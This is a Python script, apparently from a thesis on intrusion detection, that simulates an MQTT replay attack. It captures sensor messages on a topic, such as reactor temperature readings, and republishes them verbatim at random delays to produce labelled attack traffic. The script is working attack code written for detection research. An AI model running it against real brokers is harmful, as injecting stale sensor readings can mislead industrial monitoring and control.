"""
Replay attack simulator (Chapter 3, Section 3.3.1: Replay Attack Model).

Implementation note on design choice:
Packet-level replay via Scapy sendp is achievable, but replaying a raw
captured TCP/MQTT byte stream reliably requires re-establishing correct
TCP sequence numbers against the broker, which adds substantial
complexity without changing the threat being modelled. This script
instead implements the same adversary capability -- "passive network
access sufficient to capture MQTT PUBLISH packets ... and retransmit
them at a later time on the same topic channel" -- at the MQTT session
level: the attacker subscribes (passive capture) and republishes the
identical payload through a new client session after a delay
(retransmission). The resulting on-the-wire traffic is a genuine
duplicate PUBLISH for the topic and is what the packet_capture module
and feature extractor will see and label; the detection problem is
identical either way.

Usage:
    python attacks/replay_attack.py --topic sensors/reactor1/temperature \
        --delay-min 5 --delay-max 30 --duration 1800
"""
import argparse
import json
import random
import threading
import time
from collections import deque

import paho.mqtt.client as mqtt


class ReplayAttacker:
    def __init__(self, broker_host, broker_port, topic, buffer_size,
                 delay_min, delay_max, qos, seed=None):
        self.topic = topic
        self.qos = qos
        self.delay_min = delay_min
        self.delay_max = delay_max
        self.rng = random.Random(seed)
        self.captured = deque(maxlen=buffer_size)
        self.replayed_count = 0

        self.capture_client = mqtt.Client(client_id=f"attacker-capture-{topic.replace('/', '_')}")
        self.capture_client.on_connect = self._on_connect
        self.capture_client.on_message = self._on_message
        self.capture_client.connect(broker_host, broker_port, keepalive=60)

        self.replay_client = mqtt.Client(client_id=f"attacker-replay-{topic.replace('/', '_')}")
        self.replay_client.connect(broker_host, broker_port, keepalive=60)

    def _on_connect(self, client, userdata, flags, rc):
        client.subscribe(self.topic, qos=self.qos)

    def _on_message(self, client, userdata, msg):
        self.captured.append(msg.payload)

    def _replay_loop(self, stop_time):
        self.replay_client.loop_start()
        while time.time() < stop_time:
            time.sleep(self.rng.uniform(self.delay_min, self.delay_max))
            if not self.captured:
                continue
            # Replay a previously captured payload verbatim (unmodified
            # bytes) -- this is the defining property of a replay attack,
            # as distinct from FDI where the payload itself is fabricated.
            payload = self.rng.choice(self.captured)
            self.replay_client.publish(self.topic, payload, qos=self.qos)
            self.replayed_count += 1
            try:
                decoded = json.loads(payload.decode("utf-8"))
                print(f"[replay] retransmitted seq={decoded.get('seq')} "
                      f"on {self.topic} (total replayed: {self.replayed_count})")
            except (json.JSONDecodeError, UnicodeDecodeError):
                print(f"[replay] retransmitted payload on {self.topic} "
                      f"(total replayed: {self.replayed_count})")
        self.replay_client.loop_stop()

    def run(self, duration: float):
        self.capture_client.loop_start()
        print(f"[replay] capturing on {self.topic}, warming up buffer...")
        time.sleep(min(10, duration / 4))  # let some legitimate traffic accumulate
        stop_time = time.time() + duration
        self._replay_loop(stop_time)
        self.capture_client.loop_stop()
        self.capture_client.disconnect()
        self.replay_client.disconnect()
        print(f"[replay] finished. {self.replayed_count} messages replayed on {self.topic}")


def parse_args():
    parser = argparse.ArgumentParser(description="MQTT replay attack simulator")
    parser.add_argument("--broker-host", default="127.0.0.1")
    parser.add_argument("--broker-port", type=int, default=1883)
    parser.add_argument("--topic", required=True)
    parser.add_argument("--buffer-size", type=int, default=50,
                         help="number of recent legitimate messages to hold for replay")
    parser.add_argument("--delay-min", type=float, default=5.0,
                         help="minimum seconds between replays")
    parser.add_argument("--delay-max", type=float, default=30.0,
                         help="maximum seconds between replays")
    parser.add_argument("--duration", type=float, default=1800)
    parser.add_argument("--qos", type=int, default=1, choices=[0, 1, 2])
    parser.add_argument("--seed", type=int, default=None)
    return parser.parse_args()


if __name__ == "__main__":
    args = parse_args()
    attacker = ReplayAttacker(
        args.broker_host, args.broker_port, args.topic, args.buffer_size,
        args.delay_min, args.delay_max, args.qos, args.seed,
    )
    attacker.run(args.duration)
